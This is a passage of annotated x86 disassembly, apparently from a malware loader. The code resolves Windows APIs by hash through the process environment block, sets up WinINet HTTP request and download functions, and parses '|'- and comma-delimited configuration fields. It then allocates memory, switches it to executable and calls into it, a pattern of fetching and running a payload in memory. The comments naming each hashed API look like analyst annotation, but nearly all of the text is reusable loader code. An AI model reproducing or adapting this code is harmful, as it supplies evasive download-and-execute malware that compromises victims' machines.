    mov eax, dword ptr [esp + 0x104]
.L127f:
    mov word ptr [esp + 0x5e], bx
.L1284:
    mov dword ptr [esp + 8], eax
.L1288:
    lea eax, [esp + 0x90]
.L128f:
    mov dword ptr [esp], eax
.L1292:
    mov word ptr [esp + 0x6a], bp
.L1297:
    mov byte ptr [esp + 0x60], 0x64
.L129c:
    mov byte ptr [esp + 0x6c], 0x64
.L12a1:
    call .L410
.L12a6:
    mov dword ptr [esp + 8], 1
.L12ae:
    mov dword ptr [esp + 4], 0
.L12b6:
    mov dword ptr [esp], eax
.L12b9:
    mov dword ptr [esp + 0x12c], eax
.L12c0:
    call .L830
.L12c5:
    mov word ptr [esp + 0x148], ax
.L12cd:
    mov eax, dword ptr [esp + 0x12c]
.L12d4:
    mov dword ptr [esp], eax
.L12d7:
    call .L650
.L12dc:
    mov dword ptr [esp + 4], 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L12e4:
    mov dword ptr [esp + 0x154], eax
.L12eb:
    mov eax, 0x6c6c
.L12f0:
    mov word ptr [esp + 0x61], ax
.L12f5:
    mov eax, 0x6c6c
.L12fa:
    mov word ptr [esp + 0x6d], ax
.L12ff:
    mov eax, dword ptr [esp + 0x104]
.L1306:
    mov byte ptr [esp + 0x63], 0
.L130b:
    mov dword ptr [esp + 8], eax
.L130f:
    lea eax, [esp + 0x90]
.L1316:
    mov dword ptr [esp], eax
.L1319:
    mov byte ptr [esp + 0x6f], 0
.L131e:
    call .L410
.L1323:
    mov dword ptr [esp + 4], 0xcf5cd418   /* API hash 0xcf5cd418 -> RtlReAllocateHeap */
.L132b:
    mov dword ptr [esp + 0x120], eax
.L1332:
    mov eax, dword ptr [esp + 0x104]
.L1339:
    mov dword ptr [esp + 8], eax
.L133d:
    lea eax, [esp + 0x90]
.L1344:
    mov dword ptr [esp], eax
.L1347:
    call .L410
.L134c:
    mov dword ptr [esp + 4], 0x96846bc1   /* API hash 0x96846bc1 -> LoadLibraryA */
.L1354:
    mov dword ptr [esp + 0x124], eax
.L135b:
    mov eax, dword ptr [esp + 0x108]
.L1362:
    mov dword ptr [esp + 8], eax
.L1366:
    lea eax, [esp + 0x90]
.L136d:
    mov dword ptr [esp], eax
.L1370:
    call .L410
.L1375:
    mov edx, 0x656e
.L137a:
    mov ecx, 0x3374
.L137f:
    mov word ptr [esp + 0x5c], dx
.L1384:
    lea edx, [esp + 0x58]
.L1388:
    mov word ptr [esp + 0x68], cx
.L138d:
    mov dword ptr [esp], edx
.L1390:
    mov dword ptr [esp + 0x114], eax
.L1397:
    call eax
.L1399:
    sub esp, 4
.L139c:
    mov ebx, eax
.L139e:
    lea eax, [esp + 0x64]
.L13a2:
    mov dword ptr [esp], eax
.L13a5:
    call dword ptr [esp + 0x114]
.L13ac:
    sub esp, 4
.L13af:
    mov ebp, eax
.L13b1:
    lea eax, [esp + 0x90]
.L13b8:
    mov dword ptr [esp + 8], ebx
.L13bc:
    mov dword ptr [esp + 4], 0x3a8271c1   /* API hash 0x3a8271c1 -> InternetOpenA */
.L13c4:
    mov dword ptr [esp], eax
.L13c7:
    call .L410
.L13cc:
    mov dword ptr [esp + 8], ebx
.L13d0:
    mov dword ptr [esp + 0x178], eax
.L13d7:
    lea eax, [esp + 0x90]
.L13de:
    mov dword ptr [esp + 4], 0x4d4b1176   /* API hash 0x4d4b1176 -> InternetConnectA */
.L13e6:
    mov dword ptr [esp], eax
.L13e9:
    call .L410
.L13ee:
    mov dword ptr [esp + 8], ebx
.L13f2:
    mov dword ptr [esp + 0x17c], eax
.L13f9:
    lea eax, [esp + 0x90]
.L1400:
    mov dword ptr [esp + 4], 0x815d4594   /* API hash 0x815d4594 -> HttpOpenRequestA */
.L1408:
    mov dword ptr [esp], eax
.L140b:
    call .L410
.L1410:
    mov dword ptr [esp + 8], ebx
.L1414:
    mov dword ptr [esp + 0x180], eax
.L141b:
    lea eax, [esp + 0x90]
.L1422:
    mov dword ptr [esp + 4], 0x4e850e9d   /* API hash 0x4e850e9d -> InternetSetOptionA */
.L142a:
    mov dword ptr [esp], eax
.L142d:
    call .L410
.L1432:
    mov dword ptr [esp + 8], ebx
.L1436:
    mov dword ptr [esp + 0x184], eax
.L143d:
    lea eax, [esp + 0x90]
.L1444:
    mov dword ptr [esp + 4], 0xf4bfe200   /* API hash 0xf4bfe200 -> HttpAddRequestHeadersA */
.L144c:
    mov dword ptr [esp], eax
.L144f:
    call .L410
.L1454:
    mov dword ptr [esp + 8], ebx
.L1458:
    mov dword ptr [esp + 0x188], eax
.L145f:
    lea eax, [esp + 0x90]
.L1466:
    mov dword ptr [esp + 4], 0xec855045   /* API hash 0xec855045 -> HttpSendRequestA */
.L146e:
    mov dword ptr [esp], eax
.L1471:
    call .L410
.L1476:
    mov dword ptr [esp + 8], ebx
.L147a:
    mov dword ptr [esp + 0x18c], eax
.L1481:
    lea eax, [esp + 0x90]
.L1488:
    mov dword ptr [esp + 4], 0xf756e153   /* API hash 0xf756e153 -> InternetQueryDataAvailable */
.L1490:
    mov dword ptr [esp], eax
.L1493:
    call .L410
.L1498:
    mov dword ptr [esp + 8], ebx
.L149c:
    mov dword ptr [esp + 0x190], eax
.L14a3:
    lea eax, [esp + 0x90]
.L14aa:
    mov dword ptr [esp + 4], 0xb95b24   /* API hash 0x00b95b24 -> InternetReadFile */
.L14b2:
    mov dword ptr [esp], eax
.L14b5:
    call .L410
.L14ba:
    mov dword ptr [esp + 8], ebx
.L14be:
    mov dword ptr [esp + 0x194], eax
.L14c5:
    lea eax, [esp + 0x90]
.L14cc:
    mov dword ptr [esp + 4], 0xce9b0ac8   /* API hash 0xce9b0ac8 -> InternetCloseHandle */
.L14d4:
    mov dword ptr [esp], eax
.L14d7:
    call .L410
.L14dc:
    mov dword ptr [esp + 8], ebp
.L14e0:
    mov dword ptr [esp + 0x198], eax
.L14e7:
    lea eax, [esp + 0x90]
.L14ee:
    mov dword ptr [esp + 4], 0x62cfe28a   /* API hash 0x62cfe28a -> CryptStringToBinaryA */
.L14f6:
    mov dword ptr [esp], eax
.L14f9:
    call .L410
.L14fe:
    mov dword ptr [esp + 8], ebp
.L1502:
    mov dword ptr [esp + 0x19c], eax
.L1509:
    lea eax, [esp + 0x90]
.L1510:
    mov dword ptr [esp + 4], 0xfd2d2a7   /* API hash 0x0fd2d2a7 -> CryptBinaryToStringA */
.L1518:
    mov dword ptr [esp], eax
.L151b:
    call .L410
.L1520:
    lea edx, [esi + 1]
.L1523:
    mov dword ptr [esp + 0x1a0], eax
.L152a:
    mov eax, dword ptr fs:[0x18]
.L1530:
    mov dword ptr [esp + 8], edx
.L1534:
    mov dword ptr [esp + 4], 8
.L153c:
    mov eax, dword ptr [eax + 0x30]
.L153f:
    mov eax, dword ptr [eax + 0x18]
.L1542:
    mov dword ptr [esp], eax
.L1545:
    call dword ptr [esp + 0x120]
.L154c:
    mov ebx, eax
.L154e:
    lea eax, [esi - 8]
.L1551:
    sub esp, 0xc
.L1554:
    lea ecx, [edi + eax]
.L1557:
    mov dword ptr [esp + 8], eax
.L155b:
    mov dword ptr [esp + 0xc], ecx
.L155f:
    mov dword ptr [esp], edi
.L1562:
    lea edi, [esp + 0x48]
.L1566:
    mov dword ptr [esp + 0x10], 8
.L156e:
    mov dword ptr [esp + 4], ebx
.L1572:
    mov dword ptr [esp + 0x24], ecx
.L1576:
    call .L40
.L157b:
    lea eax, [esp + 0x90]
.L1582:
    mov dword ptr [esp + 0xc], esi
.L1586:
    mov dword ptr [esp + 0x10], 0x7c
.L158e:
    mov dword ptr [esp + 8], ebx
.L1592:
    mov dword ptr [esp + 4], edi
.L1596:
    mov dword ptr [esp], eax
.L1599:
    mov dword ptr [esp + 0x48], 0
.L15a1:
    call .L1a0
.L15a6:
    mov dword ptr [esp + 0x10], 0x7c
.L15ae:
    mov dword ptr [esp + 0xc0], eax
.L15b5:
    lea eax, [esp + 0x90]
.L15bc:
    mov dword ptr [esp + 0xc], esi
.L15c0:
    mov dword ptr [esp + 8], ebx
.L15c4:
    mov dword ptr [esp + 4], edi
.L15c8:
    mov dword ptr [esp], eax
.L15cb:
    call .L1a0
.L15d0:
    mov dword ptr [esp + 0x10], 0x7c
.L15d8:
    mov dword ptr [esp + 0xc4], eax
.L15df:
    lea eax, [esp + 0x90]
.L15e6:
    mov dword ptr [esp + 0xc], esi
.L15ea:
    mov dword ptr [esp + 8], ebx
.L15ee:
    mov dword ptr [esp + 4], edi
.L15f2:
    mov dword ptr [esp], eax
.L15f5:
    call .L1a0
.L15fa:
    test eax, eax
.L15fc:
    je short .L1643
.L15fe:
    mov ebp, eax
.L1600:
    lea eax, [esp + 0xc8]
.L1607:
    mov dword ptr [esp + 8], eax
.L160b:
    lea eax, [esp + 0x90]
.L1612:
    mov dword ptr [esp + 4], ebp
.L1616:
    mov dword ptr [esp], eax
.L1619:
    call .L2070
.L161e:
    mov eax, dword ptr fs:[0x18]
.L1624:
    mov dword ptr [esp + 8], ebp
.L1628:
    mov dword ptr [esp + 4], 0
.L1630:
    mov eax, dword ptr [eax + 0x30]
.L1633:
    mov eax, dword ptr [eax + 0x18]
.L1636:
    mov dword ptr [esp], eax
.L1639:
    call dword ptr [esp + 0x128]
.L1640:
    sub esp, 0xc
.L1643:
    lea eax, [esp + 0x90]
.L164a:
    mov dword ptr [esp + 0x10], 0x7c
.L1652:
    mov dword ptr [esp + 0xc], esi
.L1656:
    mov dword ptr [esp + 8], ebx
.L165a:
    mov dword ptr [esp + 4], edi
.L165e:
    mov dword ptr [esp], eax
.L1661:
    call .L1a0
.L1666:
    mov dword ptr [esp + 0x28], eax
.L166a:
    mov ecx, eax
.L166c:
    test eax, eax
.L166e:
    je short .L168e
.L1670:
    lea eax, [esp + 0xcc]
.L1677:
    mov dword ptr [esp + 4], ecx
.L167b:
    mov dword ptr [esp + 8], eax
.L167f:
    lea eax, [esp + 0x90]
.L1686:
    mov dword ptr [esp], eax
.L1689:
    call .L2070
.L168e:
    lea eax, [esp + 0x90]
.L1695:
    mov dword ptr [esp + 0x10], 0x7c
.L169d:
    mov dword ptr [esp + 0xc], esi
.L16a1:
    mov dword ptr [esp + 8], ebx
.L16a5:
    mov dword ptr [esp + 4], edi
.L16a9:
    mov dword ptr [esp], eax
.L16ac:
    call .L1a0
.L16b1:
    mov dword ptr [esp + 0x2c], eax
.L16b5:
    mov ecx, eax
.L16b7:
    test eax, eax
.L16b9:
    je short .L16d9
.L16bb:
    lea eax, [esp + 0xd0]
.L16c2:
    mov dword ptr [esp + 4], ecx
.L16c6:
    mov dword ptr [esp + 8], eax
.L16ca:
    lea eax, [esp + 0x90]
.L16d1:
    mov dword ptr [esp], eax
.L16d4:
    call .L2070
.L16d9:
    lea eax, [esp + 0x90]
.L16e0:
    mov dword ptr [esp + 0x10], 0x7c
.L16e8:
    mov dword ptr [esp + 0xc], esi
.L16ec:
    mov dword ptr [esp + 8], ebx
.L16f0:
    mov dword ptr [esp + 4], edi
.L16f4:
    mov dword ptr [esp], eax
.L16f7:
    call .L1a0
.L16fc:
    mov dword ptr [esp + 0x30], eax
.L1700:
    mov ecx, eax
.L1702:
    test eax, eax
.L1704:
    je short .L1724
.L1706:
    lea eax, [esp + 0xd4]
.L170d:
    mov dword ptr [esp + 4], ecx
.L1711:
    mov dword ptr [esp + 8], eax
.L1715:
    lea eax, [esp + 0x90]
.L171c:
    mov dword ptr [esp], eax
.L171f:
    call .L2070
.L1724:
    lea eax, [esp + 0x90]
.L172b:
    mov dword ptr [esp + 0x10], 0x7c
.L1733:
    mov dword ptr [esp + 0xc], esi
.L1737:
    mov dword ptr [esp + 8], ebx
.L173b:
    mov dword ptr [esp + 4], edi
.L173f:
    mov dword ptr [esp], eax
.L1742:
    call .L1a0
.L1747:
    mov dword ptr [esp + 0x34], eax
.L174b:
    mov ecx, eax
.L174d:
    test eax, eax
.L174f:
    je short .L176f
.L1751:
    lea eax, [esp + 0xd8]
.L1758:
    mov dword ptr [esp + 4], ecx
.L175c:
    mov dword ptr [esp + 8], eax
.L1760:
    lea eax, [esp + 0x90]
.L1767:
    mov dword ptr [esp], eax
.L176a:
    call .L2070
.L176f:
    lea eax, [esp + 0x90]
.L1776:
    mov dword ptr [esp + 0x10], 0x7c
.L177e:
    mov dword ptr [esp + 0xc], esi
.L1782:
    mov dword ptr [esp + 8], ebx
.L1786:
    mov dword ptr [esp + 4], edi
.L178a:
    mov dword ptr [esp], eax
.L178d:
    call .L1a0
.L1792:
    mov dword ptr [esp], eax
.L1795:
    call .L2030
.L179a:
    mov dword ptr [esp + 0x10], 0x7c
.L17a2:
    mov dword ptr [esp + 0xec], eax
.L17a9:
    lea eax, [esp + 0x90]
.L17b0:
    mov dword ptr [esp + 0xc], esi
.L17b4:
    mov dword ptr [esp + 8], ebx
.L17b8:
    mov dword ptr [esp + 4], edi
.L17bc:
    mov dword ptr [esp], eax
.L17bf:
    call .L1a0
.L17c4:
    mov dword ptr [esp], eax
.L17c7:
    mov dword ptr [esp + 0x38], eax
.L17cb:
    call .L2030
.L17d0:
    mov dword ptr [esp + 0x10], 0x7c
.L17d8:
    mov dword ptr [esp + 0xe8], eax
.L17df:
    lea eax, [esp + 0x90]
.L17e6:
    mov dword ptr [esp + 0xc], esi
.L17ea:
    mov dword ptr [esp + 8], ebx
.L17ee:
    mov dword ptr [esp + 4], edi
.L17f2:
    mov dword ptr [esp], eax
.L17f5:
    call .L1a0
.L17fa:
    mov dword ptr [esp + 0x10], 0x7c
.L1802:
    mov dword ptr [esp + 0x90], eax
.L1809:
    lea eax, [esp + 0x90]
.L1810:
    mov dword ptr [esp + 0xc], esi
.L1814:
    mov dword ptr [esp + 8], ebx
.L1818:
    mov dword ptr [esp + 4], edi
.L181c:
    mov dword ptr [esp], eax
.L181f:
    call .L1a0
.L1824:
    mov dword ptr [esp], eax
.L1827:
    mov dword ptr [esp + 0x3c], eax
.L182b:
    call .L2030
.L1830:
    mov dword ptr [esp + 0x10], 0x7c
.L1838:
    mov dword ptr [esp + 0xe4], eax
.L183f:
    lea eax, [esp + 0x90]
.L1846:
    mov dword ptr [esp + 0xc], esi
.L184a:
    mov dword ptr [esp + 8], ebx
.L184e:
    mov dword ptr [esp + 4], edi
.L1852:
    mov dword ptr [esp], eax
.L1855:
    call .L1a0
.L185a:
    mov dword ptr [esp + 0x10], 0x7c
.L1862:
    mov dword ptr [esp + 0xf4], eax
.L1869:
    lea eax, [esp + 0x90]
.L1870:
    mov dword ptr [esp + 0xc], esi
.L1874:
    mov dword ptr [esp + 8], ebx
.L1878:
    mov dword ptr [esp + 4], edi
.L187c:
    mov dword ptr [esp], eax
.L187f:
    call .L1a0
.L1884:
    mov dword ptr [esp + 0x10], 0x7c
.L188c:
    mov dword ptr [esp + 0xf0], eax
.L1893:
    lea eax, [esp + 0x90]
.L189a:
    mov dword ptr [esp + 0xc], esi
.L189e:
    mov dword ptr [esp + 8], ebx
.L18a2:
    mov dword ptr [esp + 4], edi
.L18a6:
    mov dword ptr [esp], eax
.L18a9:
    call .L1a0
.L18ae:
    mov dword ptr [esp + 0x10], 0x7c
.L18b6:
    mov dword ptr [esp + 0xdc], eax
.L18bd:
    lea eax, [esp + 0x90]
.L18c4:
    mov dword ptr [esp + 0xc], esi
.L18c8:
    mov dword ptr [esp + 8], ebx
.L18cc:
    mov dword ptr [esp + 4], edi
.L18d0:
    mov dword ptr [esp], eax
.L18d3:
    call .L1a0
.L18d8:
    mov dword ptr [esp + 0x94], eax
.L18df:
    jmp short .L1948
.L18e1:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L18e8:
    lea eax, [esp + eax*4 + 0x98]
.L18ef:
    mov dword ptr [esp + 4], ebp
.L18f3:
    mov dword ptr [esp + 8], eax
.L18f7:
    lea eax, [esp + 0x90]
.L18fe:
    mov dword ptr [esp], eax
.L1901:
    call .L2070
.L1906:
    mov eax, dword ptr fs:[0x18]
.L190c:
    mov dword ptr [esp + 8], ebp
.L1910:
    mov dword ptr [esp + 4], 0
.L1918:
    mov eax, dword ptr [eax + 0x30]
.L191b:
    mov eax, dword ptr [eax + 0x18]
.L191e:
    mov dword ptr [esp], eax
.L1921:
    call dword ptr [esp + 0x128]
.L1928:
    sub esp, 0xc
.L192b:
    mov eax, dword ptr [esp + 0xe0]
.L1932:
    mov edx, dword ptr [esp + eax*4 + 0x98]
.L1939:
    cmp byte ptr [edx], 0x7c
.L193c:
    je short .L198f
.L193e:
    add eax, 1
.L1941:
    mov dword ptr [esp + 0xe0], eax
.L1948:
    lea eax, [esp + 0x90]
.L194f:
    mov dword ptr [esp + 0x10], 0x2c
.L1957:
    mov dword ptr [esp + 0xc], esi
.L195b:
    mov dword ptr [esp + 8], ebx
.L195f:
    mov dword ptr [esp + 4], edi
.L1963:
    mov dword ptr [esp], eax
.L1966:
    call .L1a0
.L196b:
    mov ebp, eax
.L196d:
    mov eax, dword ptr [esp + 0xe0]
.L1974:
    test ebp, ebp
.L1976:
    jne .L18e8
.L197c:
    mov esi, dword ptr [esp + eax*4 + 0x94]
.L1983:
    mov dword ptr [esp], esi
.L1986:
    call .L24f0
.L198b:
    mov byte ptr [esi + eax], 0
.L198f:
    mov eax, dword ptr [esp + 0x24]
.L1993:
    mov dword ptr [esp + 0xf8], eax
.L199a:
    lea eax, [esp + 0x90]
.L19a1:
    mov dword ptr [esp], eax
.L19a4:
    call .L9c0
.L19a9:
    mov edx, dword ptr [esp + 0xc0]
.L19b0:
    mov eax, dword ptr fs:[0x18]
.L19b6:
    mov dword ptr [esp + 8], edx
.L19ba:
    mov dword ptr [esp + 4], 0
.L19c2:
    mov eax, dword ptr [eax + 0x30]
.L19c5:
    mov eax, dword ptr [eax + 0x18]
.L19c8:
    mov dword ptr [esp], eax
.L19cb:
    call dword ptr [esp + 0x128]
.L19d2:
    sub esp, 0xc
.L19d5:
    mov edx, dword ptr [esp + 0xc4]
.L19dc:
    mov eax, dword ptr fs:[0x18]
.L19e2:
    mov dword ptr [esp + 8], edx
.L19e6:
    mov dword ptr [esp + 4], 0
.L19ee:
    mov eax, dword ptr [eax + 0x30]
.L19f1:
    mov eax, dword ptr [eax + 0x18]
.L19f4:
    mov dword ptr [esp], eax
.L19f7:
    call dword ptr [esp + 0x128]
.L19fe:
    sub esp, 0xc
.L1a01:
    mov edx, dword ptr [esp + 0xc8]
.L1a08:
    mov eax, dword ptr fs:[0x18]
.L1a0e:
    mov dword ptr [esp + 8], edx
.L1a12:
    mov dword ptr [esp + 4], 0
.L1a1a:
    mov eax, dword ptr [eax + 0x30]
.L1a1d:
    mov eax, dword ptr [eax + 0x18]
.L1a20:
    mov dword ptr [esp], eax
.L1a23:
    call dword ptr [esp + 0x128]
.L1a2a:
    sub esp, 0xc
.L1a2d:
    mov edx, dword ptr [esp + 0xcc]
.L1a34:
    mov eax, dword ptr fs:[0x18]
.L1a3a:
    mov dword ptr [esp + 8], edx
.L1a3e:
    mov dword ptr [esp + 4], 0
.L1a46:
    mov eax, dword ptr [eax + 0x30]
.L1a49:
    mov eax, dword ptr [eax + 0x18]
.L1a4c:
    mov dword ptr [esp], eax
.L1a4f:
    call dword ptr [esp + 0x128]
.L1a56:
    sub esp, 0xc
.L1a59:
    mov edx, dword ptr [esp + 0xd0]
.L1a60:
    mov eax, dword ptr fs:[0x18]
.L1a66:
    mov dword ptr [esp + 8], edx
.L1a6a:
    mov dword ptr [esp + 4], 0
.L1a72:
    mov eax, dword ptr [eax + 0x30]
.L1a75:
    mov eax, dword ptr [eax + 0x18]
.L1a78:
    mov dword ptr [esp], eax
.L1a7b:
    call dword ptr [esp + 0x128]
.L1a82:
    sub esp, 0xc
.L1a85:
    mov edx, dword ptr [esp + 0xd4]
.L1a8c:
    mov eax, dword ptr fs:[0x18]
.L1a92:
    mov dword ptr [esp + 8], edx
.L1a96:
    mov dword ptr [esp + 4], 0
.L1a9e:
    mov eax, dword ptr [eax + 0x30]
.L1aa1:
    mov eax, dword ptr [eax + 0x18]
.L1aa4:
    mov dword ptr [esp], eax
.L1aa7:
    call dword ptr [esp + 0x128]
.L1aae:
    sub esp, 0xc
.L1ab1:
    mov edx, dword ptr [esp + 0xd8]
.L1ab8:
    mov eax, dword ptr fs:[0x18]
.L1abe:
    mov dword ptr [esp + 8], edx
.L1ac2:
    mov dword ptr [esp + 4], 0
.L1aca:
    mov eax, dword ptr [eax + 0x30]
.L1acd:
    mov eax, dword ptr [eax + 0x18]
.L1ad0:
    mov dword ptr [esp], eax
.L1ad3:
    call dword ptr [esp + 0x128]
.L1ada:
    sub esp, 0xc
.L1add:
    mov edi, dword ptr [esp + 0x38]
.L1ae1:
    mov eax, dword ptr fs:[0x18]
.L1ae7:
    mov dword ptr [esp + 8], edi
.L1aeb:
    mov dword ptr [esp + 4], 0
.L1af3:
    mov eax, dword ptr [eax + 0x30]
.L1af6:
    mov eax, dword ptr [eax + 0x18]
.L1af9:
    mov dword ptr [esp], eax
.L1afc:
    call dword ptr [esp + 0x128]
.L1b03:
    sub esp, 0xc
.L1b06:
    mov edx, dword ptr [esp + 0x90]
.L1b0d:
    mov eax, dword ptr fs:[0x18]
.L1b13:
    mov dword ptr [esp + 8], edx
.L1b17:
    mov dword ptr [esp + 4], 0
.L1b1f:
    mov eax, dword ptr [eax + 0x30]
.L1b22:
    mov eax, dword ptr [eax + 0x18]
.L1b25:
    mov dword ptr [esp], eax
.L1b28:
    call dword ptr [esp + 0x128]
.L1b2f:
    sub esp, 0xc
.L1b32:
    mov ecx, dword ptr [esp + 0x3c]
.L1b36:
    mov eax, dword ptr fs:[0x18]
.L1b3c:
    mov dword ptr [esp + 8], ecx
.L1b40:
    mov dword ptr [esp + 4], 0
.L1b48:
    mov eax, dword ptr [eax + 0x30]
.L1b4b:
    mov eax, dword ptr [eax + 0x18]
.L1b4e:
    mov dword ptr [esp], eax
.L1b51:
    call dword ptr [esp + 0x128]
.L1b58:
    sub esp, 0xc
.L1b5b:
    mov edx, dword ptr [esp + 0xf4]
.L1b62:
    mov eax, dword ptr fs:[0x18]
.L1b68:
    mov dword ptr [esp + 8], edx
.L1b6c:
    mov dword ptr [esp + 4], 0
.L1b74:
    mov eax, dword ptr [eax + 0x30]
.L1b77:
    mov eax, dword ptr [eax + 0x18]
.L1b7a:
    mov dword ptr [esp], eax
.L1b7d:
    call dword ptr [esp + 0x128]
.L1b84:
    sub esp, 0xc
.L1b87:
    mov edx, dword ptr [esp + 0xf0]
.L1b8e:
    mov eax, dword ptr fs:[0x18]
.L1b94:
    mov dword ptr [esp + 8], edx
.L1b98:
    mov dword ptr [esp + 4], 0
.L1ba0:
    mov eax, dword ptr [eax + 0x30]
.L1ba3:
    mov eax, dword ptr [eax + 0x18]
.L1ba6:
    mov dword ptr [esp], eax
.L1ba9:
    call dword ptr [esp + 0x128]
.L1bb0:
    sub esp, 0xc
.L1bb3:
    mov edx, dword ptr [esp + 0xdc]
.L1bba:
    mov eax, dword ptr fs:[0x18]
.L1bc0:
    mov dword ptr [esp + 8], edx
.L1bc4:
    mov dword ptr [esp + 4], 0
.L1bcc:
    mov eax, dword ptr [eax + 0x30]
.L1bcf:
    mov eax, dword ptr [eax + 0x18]
.L1bd2:
    mov dword ptr [esp], eax
.L1bd5:
    call dword ptr [esp + 0x128]
.L1bdc:
    sub esp, 0xc
.L1bdf:
    mov edx, dword ptr [esp + 0x94]
.L1be6:
    mov eax, dword ptr fs:[0x18]
.L1bec:
    mov dword ptr [esp + 8], edx
.L1bf0:
    mov dword ptr [esp + 4], 0
.L1bf8:
    mov eax, dword ptr [eax + 0x30]
.L1bfb:
    mov eax, dword ptr [eax + 0x18]
.L1bfe:
    mov dword ptr [esp], eax
.L1c01:
    call dword ptr [esp + 0x128]
.L1c08:
    sub esp, 0xc
.L1c0b:
    mov eax, dword ptr fs:[0x18]
.L1c11:
    mov dword ptr [esp + 8], ebx
.L1c15:
    mov dword ptr [esp + 4], 0
.L1c1d:
    mov eax, dword ptr [eax + 0x30]
.L1c20:
    mov eax, dword ptr [eax + 0x18]
.L1c23:
    mov dword ptr [esp], eax
.L1c26:
    call dword ptr [esp + 0x128]
.L1c2d:
    sub esp, 0xc
.L1c30:
    mov edi, dword ptr [esp + 0x28]
.L1c34:
    mov eax, dword ptr fs:[0x18]
.L1c3a:
    mov dword ptr [esp + 8], edi
.L1c3e:
    mov dword ptr [esp + 4], 0
.L1c46:
    mov eax, dword ptr [eax + 0x30]
.L1c49:
    mov eax, dword ptr [eax + 0x18]
.L1c4c:
    mov dword ptr [esp], eax
.L1c4f:
    call dword ptr [esp + 0x128]
.L1c56:
    sub esp, 0xc
.L1c59:
    mov ecx, dword ptr [esp + 0x2c]
.L1c5d:
    mov eax, dword ptr fs:[0x18]
.L1c63:
    mov dword ptr [esp + 8], ecx
.L1c67:
    mov dword ptr [esp + 4], 0
.L1c6f:
    mov eax, dword ptr [eax + 0x30]
.L1c72:
    mov eax, dword ptr [eax + 0x18]
.L1c75:
    mov dword ptr [esp], eax
.L1c78:
    call dword ptr [esp + 0x128]
.L1c7f:
    sub esp, 0xc
.L1c82:
    mov edi, dword ptr [esp + 0x30]
.L1c86:
    mov eax, dword ptr fs:[0x18]
.L1c8c:
    mov dword ptr [esp + 8], edi
.L1c90:
    mov dword ptr [esp + 4], 0
.L1c98:
    mov eax, dword ptr [eax + 0x30]
.L1c9b:
    mov eax, dword ptr [eax + 0x18]
.L1c9e:
    mov dword ptr [esp], eax
.L1ca1:
    call dword ptr [esp + 0x128]
.L1ca8:
    sub esp, 0xc
.L1cab:
    mov esi, dword ptr [esp + 0x34]
.L1caf:
    mov eax, dword ptr fs:[0x18]
.L1cb5:
    mov dword ptr [esp + 8], esi
.L1cb9:
    mov dword ptr [esp + 4], 0
.L1cc1:
    mov eax, dword ptr [eax + 0x30]
.L1cc4:
    mov eax, dword ptr [eax + 0x18]
.L1cc7:
    mov dword ptr [esp], eax
.L1cca:
    call dword ptr [esp + 0x128]
.L1cd1:
    sub esp, 0xc
.L1cd4:
    mov eax, dword ptr [esp + 0xe0]
.L1cdb:
    test eax, eax
.L1cdd:
    jle short .L1d20
.L1cdf:
    xor ebx, ebx
.L1ce1:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1ce8:
    mov edx, dword ptr [esp + ebx*4 + 0x98]
.L1cef:
    add ebx, 1
.L1cf2:
    mov eax, dword ptr fs:[0x18]
.L1cf8:
    mov dword ptr [esp + 8], edx
.L1cfc:
    mov dword ptr [esp + 4], 0
.L1d04:
    mov eax, dword ptr [eax + 0x30]
.L1d07:
    mov eax, dword ptr [eax + 0x18]
.L1d0a:
    mov dword ptr [esp], eax
.L1d0d:
    call dword ptr [esp + 0x128]
.L1d14:
    sub esp, 0xc
.L1d17:
    cmp dword ptr [esp + 0xe0], ebx
.L1d1e:
    jg short .L1ce8
.L1d20:
    mov eax, dword ptr [esp + 0x100]
.L1d27:
    lea esi, [esp + 0x4c]
.L1d2b:
    lea ebx, [esp + 0x50]
.L1d2f:
    mov dword ptr [esp + 0x18], 4
.L1d37:
    mov dword ptr [esp + 0x14], 0x3000
.L1d3f:
    mov dword ptr [esp + 0x4c], eax
.L1d43:
    lea eax, [esp + 0x90]
.L1d4a:
    mov dword ptr [esp + 0x10], esi
.L1d4e:
    mov dword ptr [esp + 0xc], 0
.L1d56:
    mov dword ptr [esp + 8], ebx
.L1d5a:
    mov dword ptr [esp + 4], 0xffffffff
.L1d62:
    mov dword ptr [esp], eax
.L1d65:
    mov dword ptr [esp + 0x50], 0
.L1d6d:
    call .L2650
.L1d72:
    test eax, eax
.L1d74:
    js .L1e1c
.L1d7a:
    mov eax, dword ptr [esp + 0x50]
.L1d7e:
    test eax, eax
.L1d80:
    je .L1e0b
.L1d86:
    mov edx, dword ptr [esp + 0x100]
.L1d8d:
    mov dword ptr [esp], eax
.L1d90:
    mov dword ptr [esp + 8], edx
.L1d94:
    mov edx, dword ptr [esp + 0xfc]
.L1d9b:
    mov dword ptr [esp + 4], edx
.L1d9f:
    call .L2410
.L1da4:
    mov edx, dword ptr [esp + 0xfc]
.L1dab:
    mov eax, dword ptr fs:[0x18]
.L1db1:
    mov dword ptr [esp + 8], edx
.L1db5:
    mov dword ptr [esp + 4], 0
.L1dbd:
    mov eax, dword ptr [eax + 0x30]
.L1dc0:
    mov eax, dword ptr [eax + 0x18]
.L1dc3:
    mov dword ptr [esp], eax
.L1dc6:
    call dword ptr [esp + 0x128]
.L1dcd:
    sub esp, 0xc
.L1dd0:
    lea eax, [esp + 0x54]
.L1dd4:
    mov dword ptr [esp + 0x10], 0x20
.L1ddc:
    mov dword ptr [esp + 0x14], eax
.L1de0:
    lea eax, [esp + 0x90]
.L1de7:
    mov dword ptr [esp + 0xc], esi
.L1deb:
    mov dword ptr [esp + 8], ebx
.L1def:
    mov dword ptr [esp + 4], 0xffffffff
.L1df7:
    mov dword ptr [esp], eax
.L1dfa:
    mov dword ptr [esp + 0x54], 0
.L1e02:
    call .L2700
.L1e07:
    call dword ptr [esp + 0x50]
.L1e0b:
    mov dword ptr [esp], 0
.L1e12:
    call dword ptr [esp + 0x11c]
.L1e19:
    sub esp, 4
.L1e1c:
    add esp, 0x7c
.L1e1f:
    pop ebx
.L1e20:
    pop esi
.L1e21:
    pop edi
.L1e22:
    pop ebp
.L1e23:
    ret
.L1e24:
    nop
.L1e25:
    nop
.L1e26:
    nop
.L1e27:
    nop
.L1e28:
    nop
.L1e29:
    nop
.L1e2a:
    nop
.L1e2b:
    nop
.L1e2c:
    nop
.L1e2d:
    nop
.L1e2e:
    nop
.L1e2f:
    nop
.L1e30:
    push edi
.L1e31:
    xor eax, eax
